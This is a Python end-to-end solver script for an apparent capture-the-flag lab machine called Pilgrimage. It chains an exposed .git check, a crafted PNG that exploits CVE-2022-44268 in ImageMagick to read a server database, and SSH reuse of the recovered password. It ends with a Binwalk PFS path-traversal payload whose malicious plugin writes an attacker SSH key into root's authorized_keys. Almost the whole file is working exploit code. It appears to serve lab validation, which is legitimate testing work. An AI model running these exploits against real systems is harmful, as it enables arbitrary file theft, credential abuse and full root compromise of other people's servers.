#!/usr/bin/env python3
"""Independent player E2E: Git disclosure -> ImageMagick file read -> SSH -> Binwalk root."""
# Keep this player isolated from target internals; revalidate it after main-sync changes.
from __future__ import annotations

import os
import re
import sqlite3
import struct
import subprocess
import tempfile
import time
import zlib
from pathlib import Path
from urllib.parse import urlparse, parse_qs

import requests

BASE = os.environ.get("TARGET_URL", "http://pilgrimage.ttp").rstrip("/")
EXPECTED_USER = os.environ["EXPECTED_USER_FLAG"].strip()
EXPECTED_ROOT = os.environ["EXPECTED_ROOT_FLAG"].strip()
SSH_OPTIONS = [
    "-o", "StrictHostKeyChecking=no",
    "-o", "UserKnownHostsFile=/dev/null",
    "-o", "LogLevel=ERROR",
    "-o", "ConnectTimeout=4",
    "-o", "IdentitiesOnly=yes",
]


def png_chunk(kind: bytes, data: bytes) -> bytes:
    crc = zlib.crc32(kind + data) & 0xFFFFFFFF
    return struct.pack(">I", len(data)) + kind + data + struct.pack(">I", crc)


def make_png(profile_path: str | None = None) -> bytes:
    png = bytearray(bytes.fromhex("89504e470d0a1a0a"))
    png += png_chunk(b"IHDR", struct.pack(">IIBBBBB", 1, 1, 8, 6, 0, 0, 0))
    if profile_path is not None:
        png += png_chunk(b"tEXt", b"profile" + bytes([0]) + profile_path.encode())
    png += png_chunk(b"IDAT", zlib.compress(bytes.fromhex("00000000ff")))
    png += png_chunk(b"IEND", b"")
    return bytes(png)


def upload_image(data: bytes, filename: str) -> bytes:
    response = requests.post(
        BASE + "/",
        files={"toConvert": (filename, data, "image/png")},
        allow_redirects=False,
        timeout=30,
    )
    if response.status_code not in (301, 302, 303):
        raise AssertionError(f"Image upload did not redirect: {response.status_code} {response.text[:300]}")
    location = response.headers.get("Location", "")
    parsed = urlparse(location)
    result_url = parse_qs(parsed.query).get("message", [None])[0]
    if not result_url or not result_url.startswith("http://pilgrimage.ttp/"):
        raise AssertionError(f"Image upload/conversion failed: {result_url!r}; Location={location!r}")
    result_path = urlparse(result_url).path
    downloaded = requests.get(BASE + result_path, timeout=20)
    downloaded.raise_for_status()
    if not downloaded.content.startswith(bytes.fromhex("89504e470d0a1a0a")):
        raise AssertionError("ImageMagick output is not a PNG")
    return downloaded.content


def recover_profile(png_data: bytes) -> bytes:
    if not png_data.startswith(bytes.fromhex("89504e470d0a1a0a")):
        raise AssertionError("ImageMagick output has an invalid PNG signature")
    offset = 8
    while offset + 12 <= len(png_data):
        size = struct.unpack(">I", png_data[offset:offset + 4])[0]
        kind = png_data[offset + 4:offset + 8]
        payload = png_data[offset + 8:offset + 8 + size]
        offset += size + 12
        if kind not in (b"tEXt", b"zTXt") or bytes([0]) not in payload:
            continue
        keyword, value = payload.split(bytes([0]), 1)
        if not keyword.lower().startswith(b"raw profile type"):
            continue
        try:
            if kind == b"zTXt":
                if len(value) < 2 or value[0] != 0:
                    continue
                value = zlib.decompress(value[1:])
            lines = value.decode("latin-1").splitlines()
            if len(lines) < 4:
                continue
            # ImageMagick's Raw profile payload is:
            # blank line, profile name, decimal byte length, then hex data.
            raw = bytes.fromhex("".join(lines[3:]))
            if raw.startswith(b"SQLite format 3" + bytes([0])):
                return raw
        except (ValueError, zlib.error):
            continue
    raise AssertionError("CVE-2022-44268 did not return the requested SQLite file in Raw profile metadata")

def describe_png_chunks(png_data: bytes) -> None:
    """Print metadata structure only; never print recovered file contents."""
    offset = 8
    summary = []
    while offset + 12 <= len(png_data):
        size = struct.unpack(">I", png_data[offset:offset + 4])[0]
        kind = png_data[offset + 4:offset + 8]
        payload = png_data[offset + 8:offset + 8 + size]
        offset += size + 12
        summary.append((kind.decode("ascii", "replace"), size))
        if kind in (b"tEXt", b"zTXt") and bytes([0]) in payload:
            keyword, value = payload.split(bytes([0]), 1)
            if keyword.lower().startswith(b"raw profile type"):
                try:
                    if kind == b"zTXt" and len(value) >= 2 and value[0] == 0:
                        value = zlib.decompress(value[1:])
                    lines = value.decode("latin-1").splitlines()
                    print("[diagnostic] Raw profile chunk type/key:", kind.decode(), keyword.decode("latin-1", "replace"))
                    print("[diagnostic] Raw profile header:", repr(lines[:3]))
                    print("[diagnostic] Raw profile hex character count:", sum(len(line.strip()) for line in lines[3:]))
                except (ValueError, zlib.error):
                    print("[diagnostic] Raw profile metadata could not be decoded")
        if kind == b"IEND":
            break
    print("[diagnostic] PNG chunk summary:", summary)


def ssh_emily(password: str, command: str) -> str:
    result = subprocess.run(
        ["sshpass", "-p", password, "ssh", *SSH_OPTIONS, "emily@pilgrimage.ttp", command],
        text=True, capture_output=True, timeout=20,
    )
    if result.returncode:
        raise AssertionError(f"SSH as emily failed: {result.stderr.strip()}")
    return result.stdout.strip()


def main() -> None:
    for name, value in (("User", EXPECTED_USER), ("Root", EXPECTED_ROOT)):
        if not re.fullmatch("TTP[{][a-z2-7]{16}[}]", value):
            raise SystemExit(f"{name} Flag format is invalid")

    print("[1/5] Confirm the exposed Git repository is real and readable")
    head = requests.get(BASE + "/.git/HEAD", timeout=15)
    head.raise_for_status()
    assert head.text.strip() == "ref: refs/heads/master", head.text
    config = requests.get(BASE + "/.git/config", timeout=15)
    config.raise_for_status()
    assert "[core]" in config.text
    packs = requests.get(BASE + "/.git/objects/info/packs", timeout=15)
    packs.raise_for_status()
    assert packs.text.startswith("P pack-"), packs.text
    print("PASS: .git/HEAD, config and object pack index are served")

    print("[2/5] Upload a PNG carrying a CVE-2022-44268 profile read request")
    output = upload_image(make_png("/var/db/pilgrimage"), "database-probe.png")
    try:
        database_bytes = recover_profile(output)
    except AssertionError:
        describe_png_chunks(output)
        raise
    with tempfile.TemporaryDirectory() as temporary:
        database_path = Path(temporary) / "pilgrimage.sqlite"
        database_path.write_bytes(database_bytes)
        connection = sqlite3.connect(database_path)
        try:
            password_row = connection.execute(
                "SELECT password FROM users WHERE username = ?", ("emily",)
            ).fetchone()
        finally:
            connection.close()
    if not password_row or not password_row[0]:
        raise AssertionError("Recovered SQLite database did not contain Emily's password")
    password = password_row[0]
    print("PASS: original ImageMagick binary returned the live SQLite database")

    print("[3/5] Reuse the recovered database credential against real OpenSSH")
    identity = ssh_emily(password, "id -un")
    assert identity == "emily", identity
    boundary = ssh_emily(password, "test ! -r /var/db/pilgrimage && test ! -r /root/root.txt && echo boundary-ok")
    assert boundary == "boundary-ok", boundary
    user_flag = ssh_emily(password, "cat /home/emily/user.txt")
    assert user_flag == EXPECTED_USER, "User Flag mismatch"
    print("PASS: SSH authentication, privilege boundary and User Flag")

    print("[4/5] Confirm Emily can write to the original watched directory")
    writable = ssh_emily(password, "test -w /var/www/pilgrimage.htb/shrunk && echo writable")
    if writable != "writable":
        raise AssertionError("Emily cannot write to the root-watched shrunk directory")

    print("[5/5] Build the upstream Binwalk plugin-path PFS traversal")
    with tempfile.TemporaryDirectory() as temporary:
        root = Path(temporary)
        private_key = root / "root_key"
        public_key = root / "root_key.pub"
        subprocess.run(
            ["ssh-keygen", "-q", "-t", "rsa", "-b", "4096", "-N", "", "-f", str(private_key)],
            check=True, timeout=30,
        )
        public_key_text = public_key.read_text(encoding="ascii").strip()
        header = bytes.fromhex(
            "5046532f302e390000000000000001002e2e2f2e2e2f2e636f6e6669672f62696e77616c6b2f706c7567696e732f62696e77616c6b2e70790000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000034120000a0000000c100002e"
        )
        plugin = (
            "import binwalk.core.plugin\n"
            "import os\n"
            "class TTPRootProof(binwalk.core.plugin.Plugin):\n"
            "    def init(self):\n"
            "        if not os.path.exists('/tmp/.ttp-root-proof'):\n"
            "            os.makedirs('/root/.ssh', mode=0o700, exist_ok=True)\n"
            "            with open('/root/.ssh/authorized_keys', 'a', encoding='ascii') as stream:\n"
            f"                stream.write({public_key_text!r} + '\\n')\n"
            "            os.chmod('/root/.ssh', 0o700)\n"
            "            os.chmod('/root/.ssh/authorized_keys', 0o600)\n"
            "            open('/tmp/.ttp-root-proof', 'w').close()\n"
        ).encode("ascii")
        payload = root / "binwalk-pfs-plugin.png"
        payload.write_bytes(make_png() + header + plugin)
        uploaded = subprocess.run(
            [
                "sshpass", "-p", password, "scp", *SSH_OPTIONS,
                str(payload), "emily@pilgrimage.ttp:/var/www/pilgrimage.htb/shrunk/ttp-pfs-plugin.png",
            ],
            text=True, capture_output=True, timeout=30,
        )
        if uploaded.returncode:
            raise AssertionError(f"PFS plugin upload failed: {uploaded.stderr.strip()}")

        print("[5/5] Wait for the real root watcher and verify root SSH")
        deadline = time.monotonic() + 45
        last_error = ""
        while time.monotonic() < deadline:
            result = subprocess.run(
                ["ssh", "-i", str(private_key), *SSH_OPTIONS, "root@pilgrimage.ttp", "cat /root/root.txt"],
                text=True, capture_output=True, timeout=8,
            )
            if result.returncode == 0:
                assert result.stdout.strip() == EXPECTED_ROOT, "Root Flag mismatch"
                print("PASS: root-owned Binwalk watcher -> PFS traversal -> Root Flag")
                print("Pilgrimage full-chain E2E passed.")
                return
            last_error = result.stderr.strip()
            time.sleep(1)
        raise AssertionError(f"Root SSH key was not installed by the Binwalk watcher: {last_error}")


if __name__ == "__main__":
    main()
